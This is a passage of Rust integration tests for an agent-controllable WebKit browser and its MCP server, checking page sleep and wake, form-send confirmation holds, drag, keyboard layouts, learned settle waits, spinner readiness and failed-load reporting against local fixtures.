    assert!(
        started.elapsed() < Duration::from_millis(1900),
        "the action waited for the body: {:?}",
        started.elapsed()
    );
    app.quit();
}

/// IT-412: a page that slept and woke is still one page to the network side: what it loads after waking is listed
/// under it (the sleeping view's entry used to stay beside the new one, and a request matching both had no page).
#[test]
#[ignore]
fn it412_a_woken_pages_requests_are_its_own() {
    use serde_json::json;
    let fx = Fixtures::start();
    let host = format!("fixture.test:{}", fx.port());
    let hosts = format!("{host}=127.0.0.1:{}", fx.port());
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[
            ("PUROWSER_SLEEP_CHECK_MS", "200"),
            ("PUROWSER_NET_HOSTS", &hosts),
        ],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok(
        "hello",
        json!({"protocol": "0.1", "token": "it412-sleeper"}),
    );
    let base = format!("http://{host}");
    let p = a.ok(
        "page.open",
        json!({"url": format!("{base}/page?title=Before"), "sleep_after": 1}),
    )["page"]
        .clone();
    // Asleep: its tab has no page process, and page.list says so.
    let deadline = Instant::now() + Duration::from_secs(10);
    loop {
        let pages = a.ok("page.list", json!({}));
        let asleep = pages["pages"]
            .as_array()
            .unwrap()
            .iter()
            .any(|x| x["page"] == p && x["asleep"] == true);
        if asleep {
            break;
        }
        assert!(Instant::now() < deadline, "never slept: {pages}");
        std::thread::sleep(Duration::from_millis(200));
    }
    // A call wakes it; what it loads then is its own.
    let r = a.ok(
        "page.navigate",
        json!({"page": p, "url": format!("{base}/page?title=After")}),
    );
    assert_eq!(r["woke"], true, "{r}");
    let deadline = Instant::now() + Duration::from_secs(5);
    loop {
        let list = a.ok("net.list", json!({"page": p}));
        let found = list["exchanges"].as_array().is_some_and(|x| {
            x.iter()
                .any(|e| e["url"].as_str().is_some_and(|u| u.contains("title=After")))
        });
        if found {
            break;
        }
        assert!(
            Instant::now() < deadline,
            "the woken page's load isn't listed under it: {list}"
        );
        std::thread::sleep(Duration::from_millis(200));
    }
}

/// IT-411: answers that save the model a look: a page an action led to comes with its words when they are few; a
/// form past a view's budget is offered with its refs (not a footer's); a list replaced in place comes as the view
/// itself; `wait_for` with `then` shows the page right after.
#[test]
#[ignore]
fn it411_answers_that_save_a_look() {
    use serde_json::json;
    use std::io::{BufRead, BufReader, Write};
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Start")]);
    app.wait(None, "finished", 0);
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    std::thread::spawn(move || {
        let client = pw_mcp::client::Client::new(socket, "save-a-look");
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut tool = |name: &str, arguments: Value| -> String {
        id += 1;
        let (method, params) = if name == "initialize" {
            (
                "initialize",
                json!({"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "it", "version": "0"}}),
            )
        } else {
            ("tools/call", json!({"name": name, "arguments": arguments}))
        };
        writeln!(
            in_tx,
            "{}",
            json!({"jsonrpc": "2.0", "id": id, "method": method, "params": params})
        )
        .unwrap();
        // The reply to this call (notifications have no id).
        let v: Value = loop {
            let mut line = String::new();
            out.read_line(&mut line).unwrap();
            let v: Value = serde_json::from_str(&line).unwrap();
            if v["id"] == id {
                break v;
            }
        };
        assert_ne!(v["result"]["isError"], true, "{name}: {v}");
        v["result"]["content"][0]["text"]
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    let ref_in = |view: &str, role: &str, name: &str| -> u32 {
        let line = view
            .lines()
            .find(|l| l.contains(&format!("{role} \"{name}\"")))
            .unwrap_or_else(|| panic!("no {role} {name:?} in {view}"));
        let at = line.find(&format!("{role} \"{name}\"")).unwrap();
        let head = &line[..at];
        head.rsplit('[')
            .next()
            .unwrap()
            .split(']')
            .next()
            .unwrap()
            .parse()
            .unwrap()
    };
    tool("initialize", json!({}));
    let page_of = |text: &str| text.split_whitespace().nth(1).unwrap().to_string();

    // A form far down: offered with its refs, the footer's not; typed into and sent without a search.
    let opened = tool("open_page", json!({"url": fx.url("/far-form")}));
    let page = page_of(&opened);
    assert!(
        opened.contains("further down, form “Request access”"),
        "{opened}"
    );
    assert!(!opened.contains("form “Newsletter”"), "{opened}");
    let line = opened
        .lines()
        .find(|l| l.contains("further down, form “Request access”"))
        .unwrap()
        .to_string();
    let team = ref_in(&line, "textbox", "Team name");
    let send = ref_in(&line, "button", "Request access");
    tool("type", json!({"page": page, "ref": team, "text": "Rust"}));
    // Another page with few words: they come with the click.
    let clicked = tool("click", json!({"page": page, "ref": send, "confirm": true}));
    assert!(clicked.contains("its text:"), "{clicked}");
    assert!(clicked.contains("Requested"), "{clicked}");

    // A list replaced in place: the view itself, and wait_for with then shows the page at once.
    let opened = tool("open_page", json!({"url": fx.url("/swap")}));
    let page = page_of(&opened);
    let go = ref_in(&opened, "button", "Show B");
    tool("click", json!({"page": page, "ref": go}));
    let waited = tool(
        "wait_for",
        json!({"page": page, "text": "Item B49", "then": "view"}),
    );
    assert!(waited.contains("button \"Item B0\""), "{waited}");
    // Another address: the same one would be the tab already swapped.
    let opened = tool("open_page", json!({"url": fx.url("/swap?again=1")}));
    let page = page_of(&opened);
    let go = ref_in(&opened, "button", "Show B");
    tool("wait_for", json!({"page": page, "text": "Item A0"}));
    let clicked = tool("click", json!({"page": page, "ref": go}));
    // The swap comes a moment after the click; the settle waits for it, then says what the page is now.
    assert!(
        clicked.contains("it is now:") && clicked.contains("button \"Item B1\""),
        "{clicked}"
    );
}

/// IT-410: typed into a field of a form that posts through a button that names no send, the MCP answer shows what
/// the form would send and how to confirm, by the browser's own rule, so the first click goes with `confirm: true`;
/// a form that only gets shows nothing; a line break in a one-line field can't send the form around the hold.
#[test]
#[ignore]
fn it410_a_typed_form_shows_its_send() {
    use serde_json::json;
    use std::io::{BufRead, BufReader, Write};
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Start")]);
    app.wait(None, "finished", 0);
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    std::thread::spawn(move || {
        let client = pw_mcp::client::Client::new(socket, "send-preview");
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut tool = |name: &str, arguments: Value| -> String {
        id += 1;
        let (method, params) = if name == "initialize" {
            (
                "initialize",
                json!({"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "it", "version": "0"}}),
            )
        } else {
            ("tools/call", json!({"name": name, "arguments": arguments}))
        };
        writeln!(
            in_tx,
            "{}",
            json!({"jsonrpc": "2.0", "id": id, "method": method, "params": params})
        )
        .unwrap();
        // The reply to this call (notifications have no id).
        let v: Value = loop {
            let mut line = String::new();
            out.read_line(&mut line).unwrap();
            let v: Value = serde_json::from_str(&line).unwrap();
            if v["id"] == id {
                break v;
            }
        };
        assert_ne!(v["result"]["isError"], true, "{name}: {v}");
        v["result"]["content"][0]["text"]
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    let ref_in = |view: &str, role: &str, name: &str| -> u32 {
        let line = view
            .lines()
            .find(|l| l.contains(&format!("] {role} \"{name}\"")))
            .unwrap_or_else(|| panic!("no {role} {name:?} in {view}"));
        line.trim_start()
            .trim_start_matches('[')
            .split(']')
            .next()
            .unwrap()
            .parse()
            .unwrap()
    };
    tool("initialize", json!({}));
    let opened = tool("open_page", json!({"url": fx.url("/forms-by-method")}));
    let page = opened
        .split_whitespace()
        .nth(1)
        .unwrap_or_else(|| panic!("open_page: {opened:?}"))
        .to_string();
    let view = tool("view", json!({"page": page}));
    let amount = ref_in(&view, "textbox", "Amount");
    let typed = tool(
        "type",
        json!({"page": page, "ref": amount, "text": "7", "clear": true}),
    );
    assert!(
        typed.contains("“Continue” sends this form")
            && typed.contains("What it would send:")
            && typed.contains("“Amount”: 7")
            && typed.contains("with confirm: true"),
        "{typed}"
    );
    // A form that only gets (a search) has no send to show.
    let search = ref_in(&view, "textbox", "Search");
    let typed = tool("type", json!({"page": page, "ref": search, "text": "x"}));
    assert!(!typed.contains("sends this form"), "{typed}");
    // A line break where Enter would send the form: refused before a key goes, through the protocol too.
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "send-preview"}));
    let pages = a.ok("page.list", json!({}));
    let p = pages["pages"]
        .as_array()
        .unwrap()
        .iter()
        .find(|x| {
            x["url"]
                .as_str()
                .is_some_and(|u| u.contains("forms-by-method"))
        })
        .map(|x| x["page"].clone())
        .expect("the MCP server's page is the same agent's");
    let r = a.call_raw(
        "act.type",
        json!({"page": p, "target": {"ref": amount}, "text": "9\n"}),
    );
    assert_eq!(r.err().as_deref(), Some("invalid_request"));
    assert!(
        a.last_error.to_string().contains("line break"),
        "{}",
        a.last_error
    );
    let r = a.call_raw(
        "act.fill_form",
        json!({"page": p, "fields": [{"target": {"ref": amount}, "text": "9\n"}]}),
    );
    assert_eq!(r.err().as_deref(), Some("invalid_request"));
    assert!(
        a.last_error.to_string().contains("line break"),
        "{}",
        a.last_error
    );
    // Enter by another of its names is held as Enter is, and so is Shift+Enter in a one-line field (it submits too).
    a.ok("act.click", json!({"page": p, "target": {"ref": amount}}));
    let r = a.call_raw("act.press", json!({"page": p, "key": "Return"}));
    assert_eq!(r.err().as_deref(), Some("needs_confirmation"));
    let r = a.call_raw("act.press", json!({"page": p, "key": "Shift+Return"}));
    assert_eq!(r.err().as_deref(), Some("needs_confirmation"));
    // In a message box Shift+Enter is a new line and goes; Enter, ⌘Enter and Option+Enter there are held, and
    // Shift+Enter on the form's button is.
    let shop = a.ok("page.open", json!({"url": fx.url("/assistant/shop")}))["page"].clone();
    let comment = json!({"selector": "textarea[name=comment]"});
    // Aimed at the box every time, as a model does: the box already has the keys, so no call clicks it again (a
    // click could put the caret on the first line, before the new line).
    a.ok(
        "act.type",
        json!({"page": shop, "target": comment, "text": "One"}),
    );
    a.ok(
        "act.press",
        json!({"page": shop, "target": comment, "key": "Shift+Return"}),
    );
    a.ok(
        "act.type",
        json!({"page": shop, "target": comment, "text": "Two"}),
    );
    let tree = a.ok("tree.view", json!({"page": shop}));
    assert_eq!(node(&tree, "textbox", "Comment")["value"], "One\nTwo");
    let post = json!({"selector": "form[action='/assistant/comment'] button"});
    for (target, key) in [
        (&comment, "Return"),
        (&comment, "Cmd+Return"),
        (&comment, "Option+Return"),
        (&post, "Shift+Return"),
    ] {
        let r = a.call_raw(
            "act.press",
            json!({"page": shop, "target": target, "key": key}),
        );
        assert_eq!(
            r.err().as_deref(),
            Some("needs_confirmation"),
            "{key} on {target}"
        );
    }
    // A one-line field inside an editable region is still one line: Shift+Enter there sends its form, and is held.
    let editor = a.ok("page.open", json!({"url": fx.url("/editor-form")}))["page"].clone();
    let tag = json!({"selector": "#editor-tag"});
    a.ok(
        "act.type",
        json!({"page": editor, "target": tag, "text": "Three"}),
    );
    let r = a.call_raw("act.press", json!({"page": editor, "key": "Shift+Return"}));
    assert_eq!(
        r.err().as_deref(),
        Some("needs_confirmation"),
        "Shift+Return in a field inside an editable region"
    );
    // A box typed into is clicked once, to give it the keys; typing on into it, aimed at it, clicks no more.
    let draft = json!({"selector": "#draft"});
    a.ok(
        "act.type",
        json!({"page": editor, "target": draft, "text": "Four"}),
    );
    a.ok(
        "act.press",
        json!({"page": editor, "target": draft, "key": "Shift+Return"}),
    );
    a.ok(
        "act.type",
        json!({"page": editor, "target": draft, "text": "Five"}),
    );
    let tree = a.ok("tree.view", json!({"page": editor}));
    assert_eq!(node(&tree, "textbox", "Draft")["value"], "Four\nFive");
    // (Typing is done by now: the title is final.)
    wait_title(&mut a, &editor, "clicks 1");
    // Other tests post to the same fixture: none of these words arrived.
    let posted = pw_stress::fixtures::ASSISTANT_COMMENTS
        .lock()
        .unwrap()
        .clone();
    assert!(
        !posted
            .iter()
            .any(|c| c.contains("One") || c.contains("Three")),
        "{posted:?}"
    );
    // The first click, confirmed with what was shown, goes at once.
    let cont = ref_in(&view, "button", "Continue");
    let clicked = tool("click", json!({"page": page, "ref": cont, "confirm": true}));
    assert!(!clicked.contains("not done yet"), "{clicked}");
    let read = tool("wait_for", json!({"page": page, "text": "Paid"}));
    assert!(!read.is_empty(), "{read}");
}

/// IT-409: an HTML5 drag at the `instant` pace takes, every time: the release waits until the page has answered the
/// drag over its drop target (at once, its last answer was the one from where the drag set off, or none).
#[test]
#[ignore]
fn it409_an_instant_drag_drops() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok(
        "hello",
        json!({"protocol": "0.1", "token": "drag", "pace": "instant"}),
    );
    let p = a.ok("page.open", json!({"url": fx.url("/board")}))["page"].clone();
    let mut missed = vec![];
    for i in 0..6 {
        let tree = a.ok("tree.view", json!({"page": p}));
        let to = if i % 2 == 0 { "Shortlist" } else { "Applied" };
        let target = node(&tree, "region", to)["ref"].clone();
        let ken = node(&tree, "generic", "Ken Ito")["ref"].clone();
        a.ok(
            "act.drag",
            json!({"page": p, "target": {"ref": ken}, "to": {"ref": target}}),
        );
        let tree = a.ok("tree.view", json!({"page": p}));
        if node(&tree, "generic", "Ken Ito")["within"] != target {
            missed.push(i);
        }
    }
    assert!(missed.is_empty(), "drags that didn't take: {missed:?}");
    app.quit();
}

/// IT-408 (D-45): a counter's button pressed again within a second: the number it changes is the press's reaction,
/// not a node that keeps changing, so the answer comes once the page is quiet after it (as for the first press), not
/// after the whole wait for a first sign. A clock that ticks by itself stays no reaction: a press that changes nothing
/// beside it waits the whole wait.
#[test]
#[ignore]
fn it408_a_counter_pressed_again_answers_as_quickly() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok(
        "hello",
        json!({"protocol": "0.1", "token": "stepper", "pace": "instant"}),
    );
    let p = a.ok("page.open", json!({"url": fx.url("/stepper")}))["page"].clone();
    // The clock has ticked by itself for a while: a press that changes nothing beside it waits the whole wait (first,
    // before the site has earned a shorter one).
    std::thread::sleep(Duration::from_secs(2));
    let still = a.ok(
        "act.click",
        json!({"page": p, "target": {"selector": "#still"}}),
    );
    assert!(
        still["settled_ms"].as_u64().unwrap() >= 580,
        "the clock was taken for a reaction: {still}"
    );
    let mut times = vec![];
    for _ in 0..4 {
        let r = a.ok(
            "act.click",
            json!({"page": p, "target": {"selector": "#plus"}}),
        );
        times.push(r["settled_ms"].as_u64().unwrap());
        std::thread::sleep(Duration::from_millis(150));
    }
    let n = app.call(Command::Eval {
        tab: Some(page_tab(&p)),
        js: "document.getElementById('n').textContent".into(),
    });
    assert_eq!(n, json!("4"));
    assert!(
        times[1..].iter().all(|t| *t < 540),
        "presses after the first waited the whole first-sign wait: {times:?}"
    );
    app.quit();
}

/// IT-407: typed text goes as a person on this Mac types it: each character as the key, and the Shift and Option,
/// that type it on the keyboard layout the Mac has (on a Turkish Q keyboard "." is the key a US one has "/" on, and
/// "@" is Option+Q). Holds on any layout: what the page heard is set beside what the layout says.
#[test]
#[ignore]
fn it407_typed_text_follows_the_keyboard_layout() {
    use serde_json::json;
    // Carbon virtual key codes → the `code` a page reads.
    const CODES: [&str; 51] = [
        "KeyA",
        "KeyS",
        "KeyD",
        "KeyF",
        "KeyH",
        "KeyG",
        "KeyZ",
        "KeyX",
        "KeyC",
        "KeyV",
        "IntlBackslash",
        "KeyB",
        "KeyQ",
        "KeyW",
        "KeyE",
        "KeyR",
        "KeyY",
        "KeyT",
        "Digit1",
        "Digit2",
        "Digit3",
        "Digit4",
        "Digit6",
        "Digit5",
        "Equal",
        "Digit9",
        "Digit7",
        "Minus",
        "Digit8",
        "Digit0",
        "BracketRight",
        "KeyO",
        "KeyU",
        "BracketLeft",
        "KeyI",
        "KeyP",
        "Enter",
        "KeyL",
        "KeyJ",
        "Quote",
        "KeyK",
        "Semicolon",
        "Backslash",
        "Comma",
        "Slash",
        "KeyN",
        "KeyM",
        "Period",
        "Tab",
        "Space",
        "Backquote",
    ];
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok(
        "hello",
        json!({"protocol": "0.1", "token": "layout", "pace": "instant"}),
    );
    let p = a.ok("page.open", json!({"url": fx.url("/layout")}))["page"].clone();
    let text = "Alex.Doe@example.com i-x'2";
    a.ok(
        "act.type",
        json!({"page": p, "target": {"selector": "#t"}, "text": text}),
    );
    let value = app.call(Command::Eval {
        tab: Some(page_tab(&p)),
        js: "document.getElementById('t').value".into(),
    });
    assert_eq!(value, json!(text));
    let downs = app.call(Command::Eval {
        tab: Some(page_tab(&p)),
        js: "JSON.stringify(__downs.filter((d) => !['Shift', 'Alt', 'Meta', 'Control'].includes(d[0])))"
            .into(),
    });
    let downs: Vec<(String, String, bool, bool)> =
        serde_json::from_str(downs.as_str().unwrap()).unwrap();
    let keys = app.call(Command::TestTypingKeys { text: text.into() });
    let keys = keys.as_array().unwrap();
    assert_eq!(downs.len(), text.chars().count(), "{downs:?}");
    for ((c, down), want) in text.chars().zip(&downs).zip(keys) {
        assert_eq!(down.0, c.to_string(), "{downs:?}");
        if want.is_null() {
            continue; // no key for it on this layout: typed as before
        }
        let code = CODES[want["code"].as_u64().unwrap() as usize];
        assert_eq!(
            (down.1.as_str(), down.2, down.3),
            (code, want["shift"] == true, want["option"] == true),
            "{c:?}: the page heard {down:?}, the layout types it with {want}"
        );
    }
    app.quit();
}

/// IT-406 (D-45): a site whose presses are answered quickly earns a shorter wait for a first sign: after three quick
/// reactions, a press that changes nothing is answered sooner. A late reaction after such an answer sends the site
/// back to the full wait. A request the press sets off after the shorter wait is still waited for.
#[test]
#[ignore]
fn it406_a_quick_site_earns_a_shorter_wait() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok(
        "hello",
        json!({"protocol": "0.1", "token": "learn", "pace": "instant"}),
    );
    let p = a.ok("page.open", json!({"url": fx.url("/answers")}))["page"].clone();
    let press = |a: &mut Agent, id: &str| -> u64 {
        let r = a.ok("act.click", json!({"page": p, "target": {"selector": id}}));
        // Presses more than a second apart: a node changed twice within a second counts as one that keeps changing.
        std::thread::sleep(Duration::from_millis(1100));
        r["settled_ms"].as_u64().unwrap()
    };
    let full = press(&mut a, "#never");
    assert!(
        full >= 580,
        "the full wait before anything is learned: {full}"
    );
    for _ in 0..3 {
        press(&mut a, "#now");
    }
    let earned = press(&mut a, "#never");
    assert!(
        earned < 450,
        "a press that changes nothing, on a quick site: {earned} ms"
    );
    // A late reaction (450 ms after the press) is past the shorter wait: answered as nothing yet, and the page
    // changing after that sends the site back to the full wait.
    press(&mut a, "#late");
    let back = press(&mut a, "#never");
    assert!(
        back >= 580,
        "back to the full wait after a late reaction: {back} ms"
    );
    // Earned again: a request the press sets off 300 ms after it (past the shorter wait) is still the press's, and
    // what its answer brings (at about 700 ms) is in the answer.
    for _ in 0..3 {
        press(&mut a, "#now");
    }
    assert!(press(&mut a, "#never") < 450, "earned again");
    let asked = press(&mut a, "#asks");
    assert!(
        asked >= 900,
        "the press's request, set off after the shorter wait, wasn't waited for: {asked} ms"
    );
    // What the site earned outlives the launch, and goes with the history.
    drop(a);
    let profile = app.quit_keep_profile();
    let mut app = App::launch_in(profile, &["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok(
        "hello",
        json!({"protocol": "0.1", "token": "learn", "pace": "instant"}),
    );
    let p = a.ok("page.open", json!({"url": fx.url("/answers")}))["page"].clone();
    let press = |a: &mut Agent, id: &str| -> u64 {
        let r = a.ok("act.click", json!({"page": p, "target": {"selector": id}}));
        std::thread::sleep(Duration::from_millis(1100));
        r["settled_ms"].as_u64().unwrap()
    };
    let kept = press(&mut a, "#never");
    assert!(kept < 450, "earned in the last launch: {kept} ms");
    app.call(Command::ClearData {
        history: true,
        site_data: false,
        cache: false,
        range: "hour".into(),
    });
    let cleared = press(&mut a, "#never");
    assert!(
        cleared >= 580,
        "the full wait once the history is cleared: {cleared} ms"
    );
    // The saved waits hold nothing of the site once cleared (the writer's tick is a second).
    let site = fx.url("");
    let saved = |app: &App| {
        std::thread::sleep(Duration::from_millis(1500));
        std::fs::read_to_string(app.profile().join("site-waits.json")).unwrap_or_default()
    };
    assert!(!saved(&app).contains(&site), "{}", saved(&app));
    // A press still settling when the history is cleared puts nothing back: its reaction (450 ms after it) comes
    // after the clearing.
    let mut b = Agent::connect(app.profile());
    b.ok(
        "hello",
        json!({"protocol": "0.1", "token": "learn", "pace": "instant"}),
    );
    std::thread::scope(|scope| {
        let pressing = scope.spawn(|| {
            b.ok(
                "act.click",
                json!({"page": p, "target": {"selector": "#late"}}),
            )
        });
        std::thread::sleep(Duration::from_millis(200));
        app.call(Command::ClearData {
            history: true,
            site_data: false,
            cache: false,
            range: "hour".into(),
        });
        pressing.join().unwrap();
    });
    assert!(!saved(&app).contains(&site), "{}", saved(&app));
    drop(b);
    // Earned again and saved (the writer's tick is a second); then a shorter "nothing changed" whose page closes
    // before anything could bear it out: the site isn't trusted with the shorter wait in the next launch.
    for _ in 0..3 {
        press(&mut a, "#now");
    }
    std::thread::sleep(Duration::from_millis(1500));
    assert!(press(&mut a, "#never") < 450, "earned after the clearing");
    a.ok("page.close", json!({"page": p}));
    drop(a);
    let profile = app.quit_keep_profile();
    let mut app = App::launch_in(profile, &["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok(
        "hello",
        json!({"protocol": "0.1", "token": "learn", "pace": "instant"}),
    );
    let p = a.ok("page.open", json!({"url": fx.url("/answers")}))["page"].clone();
    let r = a.ok(
        "act.click",
        json!({"page": p, "target": {"selector": "#never"}}),
    );
    let doubted = r["settled_ms"].as_u64().unwrap();
    assert!(
        doubted >= 580,
        "a shorter answer its closed page never bore out: full wait next launch, {doubted} ms"
    );
    // A save while a shorter answer is unconfirmed leaves its site out; one after the answer is borne out has it
    // again. Another site (another port) gives the saves a reason to happen meanwhile.
    let other = Fixtures::start();
    let on = |a: &mut Agent, page: &Value, id: &str| -> u64 {
        let r = a.ok(
            "act.click",
            json!({"page": page, "target": {"selector": id}}),
        );
        std::thread::sleep(Duration::from_millis(1100));
        r["settled_ms"].as_u64().unwrap()
    };
    // Earned and saved, then a "nothing changed" by the shorter wait, unconfirmed, and a save (the other site
    // learned something): the next launch has no shorter wait for the first site.
    let earn = |a: &mut Agent, page: &Value| {
        for _ in 0..3 {
            on(a, page, "#now");
        }
        std::thread::sleep(Duration::from_millis(1500));
        assert!(on(a, page, "#never") < 450, "earned");
    };
    let relaunch = |app: App| -> (App, Agent, Value, Value) {
        let profile = app.quit_keep_profile();
        let mut app = App::launch_in(profile, &["--control", &fx.url("/page?title=Human")]);
        app.wait(None, "finished", 0);
        let mut a = Agent::connect(app.profile());
        a.ok(
            "hello",
            json!({"protocol": "0.1", "token": "learn", "pace": "instant"}),
        );
        let p = a.ok("page.open", json!({"url": fx.url("/answers")}))["page"].clone();
        let q = a.ok("page.open", json!({"url": other.url("/answers")}))["page"].clone();
        (app, a, p, q)
    };
    let q = a.ok("page.open", json!({"url": other.url("/answers")}))["page"].clone();
    earn(&mut a, &p);
    on(&mut a, &q, "#now");
    std::thread::sleep(Duration::from_millis(1500));
    drop(a);
    let (app, mut a, p, q) = relaunch(app);
    let unconfirmed = on(&mut a, &p, "#never");
    assert!(
        unconfirmed >= 580,
        "saved while its shorter answer was unconfirmed: full wait next launch, {unconfirmed} ms"
    );
    // The same, then a press that bears the answer out (the page didn't change; its reaction is a request, which
    // teaches nothing): saved with the site again, kept in the next launch.
    earn(&mut a, &p);
    on(&mut a, &q, "#now");
    std::thread::sleep(Duration::from_millis(1500));
    on(&mut a, &p, "#asks");
    std::thread::sleep(Duration::from_millis(1500));
    drop(a);
    let (app, mut a, p, _) = relaunch(app);
    let confirmed = on(&mut a, &p, "#never");
    assert!(
        confirmed < 450,
        "borne out after a save that left it out: kept next launch, {confirmed} ms"
    );
    drop(a);
    app.quit();
}

/// IT-415: a page that shows a spinner named `loader` while a section's data is on its way, with nothing else going
/// on for most of a second, is handed over with that section; a part that only carries the name holds nothing.
#[test]
#[ignore]
fn it415_a_loader_holds_the_page_until_its_content() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_READY_MAX_MS", "4000")],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "it415"}));
    let opened = a.ok("page.open", json!({"url": fx.url("/ready/loader")}));
    let text = a.ok("tree.read", json!({"page": opened["page"]}))["text"].clone();
    assert!(
        text.as_str().unwrap().contains("Entry version"),
        "handed over before the section came: {opened} {text}"
    );
    assert_eq!(opened["readiness"]["ready"], true, "{opened}");
    // The part named so, alone: ready as any still page is, not after the two seconds a stale marker costs.
    let opened = a.ok("page.open", json!({"url": fx.url("/ready/loader-part")}));
    assert_eq!(opened["readiness"]["ready"], true, "{opened}");
    assert!(
        opened["readiness"]["ms"].as_u64().unwrap() < 1200,
        "{opened}"
    );
    // A slow answer: the spinner turns over 2.6 s of nothing (no request seen, no change). Still waited for: only a
    // marker that doesn't move is taken for one left behind.
    let opened = a.ok("page.open", json!({"url": fx.url("/ready/loader?ms=2600")}));
    let text = a.ok("tree.read", json!({"page": opened["page"]}))["text"].clone();
    assert!(
        text.as_str().unwrap().contains("Entry version"),
        "{opened} {text}"
    );
    // One that never ends: handed over at the wait's bound, not ready, saying what it waited for.
    let opened = a.ok(
        "page.open",
        json!({"url": fx.url("/ready/loader?ms=60000")}),
    );
    assert_eq!(opened["readiness"]["ready"], false, "{opened}");
    assert_eq!(opened["readiness"]["waiting_for"], "a spinner", "{opened}");
    // A slow site: the document's own script takes past the load wait. Its shell says a lot, and isn't the page:
    // handed over once the script has run.
    let opened = a.ok("page.open", json!({"url": fx.url("/ready/shell")}));
    let text = a.ok("tree.read", json!({"page": opened["page"]}))["text"].clone();
    assert!(
        text.as_str().unwrap().contains("The app is here"),
        "{opened} {text}"
    );
    // A page that has its text: a spinner further down (it spins until scrolled to) isn't waited for.
    let opened = a.ok("page.open", json!({"url": fx.url("/ready/loader-below")}));
    assert_eq!(opened["readiness"]["ready"], true, "{opened}");
    assert!(
        opened["readiness"]["ms"].as_u64().unwrap() < 1200,
        "{opened}"
    );
    app.quit();
}

/// IT-414: a load that fails before its page comes is `nav_failed` with WebKit's reason, not an empty page handed
/// over; a network hiccup (the connection closed with no answer) is asked for once more.
#[test]
#[ignore]
fn it414_a_failed_load_says_so() {
    use serde_json::json;
    let fx = Fixtures::start();
    // A made-up site whose address nothing listens on (only the profile's proxy resolves the name).
    let nobody = {
        let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        l.local_addr().unwrap().port()
    };
    let hosts = format!("refuses.test:80=127.0.0.1:{nobody}");
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[
            ("PUROWSER_SLEEP_CHECK_MS", "200"),
            ("PUROWSER_NET_HOSTS", &hosts),
        ],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "it414"}));
    let count = |a: &mut Agent| {
        a.ok("page.list", json!({}))["pages"]
            .as_array()
            .unwrap()
            .len()
    };
    let before = count(&mut a);
    // Nothing listens there: told why, and the page the call made is gone.
    let closed = {
        let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        format!("http://127.0.0.1:{}/", l.local_addr().unwrap().port())
    };
    let r = a.call_raw("page.open", json!({"url": closed}));
    assert_eq!(r.err().as_deref(), Some("nav_failed"), "{}", a.last_error);
    let message = a.last_error["message"]
        .as_str()
        .unwrap_or_default()
        .to_string();
    assert!(message.starts_with("the page didn't load: "), "{message}");
    assert_eq!(count(&mut a), before, "the failed page stayed open");
    // Sent there from a page it has: told so too, and the page stays.
    let p = a.ok("page.open", json!({"url": fx.url("/page?title=Here")}))["page"].clone();
    let r = a.call_raw("page.navigate", json!({"page": p, "url": closed}));
    assert_eq!(r.err().as_deref(), Some("nav_failed"), "{}", a.last_error);
    assert_eq!(count(&mut a), before + 1);
    // A port WebKit won't use: the load goes without a word (the page stays blank). Told too.
    let r = a.call_raw("page.open", json!({"url": "http://127.0.0.1:1/"}));
    assert_eq!(r.err().as_deref(), Some("nav_failed"), "{}", a.last_error);
    assert_eq!(count(&mut a), before + 1);
    // Connections closed with no answer, past the network layer's own tries (four, then "The network connection was
    // lost."): asked again once, and the page comes.
    let info = a.ok(
        "page.open",
        json!({"url": fx.url("/drop-once?n=it414&drops=4")}),
    );
    assert_eq!(info["title"], "Came", "{info}");
    assert_eq!(fx.requests_matching("/drop-once").len(), 5);
    // Sites elsewhere go through the profile's proxy, where the engine calls every failure "the connection was
    // lost": the agent is told what was wrong. A name that doesn't resolve, a site that refuses.
    let r = a.call_raw("page.open", json!({"url": "http://purowser-test.invalid/"}));
